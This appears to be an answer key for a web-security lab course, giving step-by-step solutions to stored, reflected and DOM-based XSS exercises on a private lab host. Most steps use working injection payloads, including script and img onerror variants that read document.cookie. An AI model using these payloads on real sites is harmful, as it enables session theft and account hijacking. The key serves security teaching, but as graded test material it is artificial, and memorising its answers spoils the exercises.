## 11.1
```bash
#Open http://192.168.100.11/ in the browser
#Select the Stored XSS tab
#Enter the following payload in the message field:
<u>XSS</u>
#Click Send! (the message is displayed as underlined text)
#Task completes automatically
#If not, open http://192.168.100.11/status and submit the flag on the platform
```

## 11.2
```bash
#Open http://192.168.100.11/ in the browser
#Select the Stored XSS tab
#Enter the following payload in the message field:
<script>alert('XSS')</script>
#Click Send! (an alert displaying XSS appears)
#Click OK
#If the task does not complete automatically, open http://192.168.100.11/status and submit the flag on the platform
```

## 11.3
```bash
#Open http://192.168.100.11/ in the browser
#Select the Stored XSS tab
#Enter the following payload in the message field:
<script>alert(document.cookie)</script>
#Click Send! (an alert displaying the cookie appears)
#Click OK
#If the task does not complete automatically, open http://192.168.100.11/status and submit the flag on the platform
```

## 11.4
```bash
#Open http://192.168.100.11/reflected/ in the browser
#Enter the following payload in the name field:
<script>alert(document.cookie)</script>
#Submit the form (an alert displaying the cookie appears)
#Click OK
#If the task does not complete automatically, open http://192.168.100.11/status and submit the flag on the platform
```

## 11.5
```bash
#Open http://192.168.100.11/dom/ in the browser
#Enter the following payload in the favourite fruit field:
<img src="nonexistenterror" onerror="alert(document.cookie)">
#Click Poll! (an alert displaying the test cookie appears)
#Click OK
#If the task does not complete automatically, open http://192.168.100.11/status and submit the flag on the platform
```
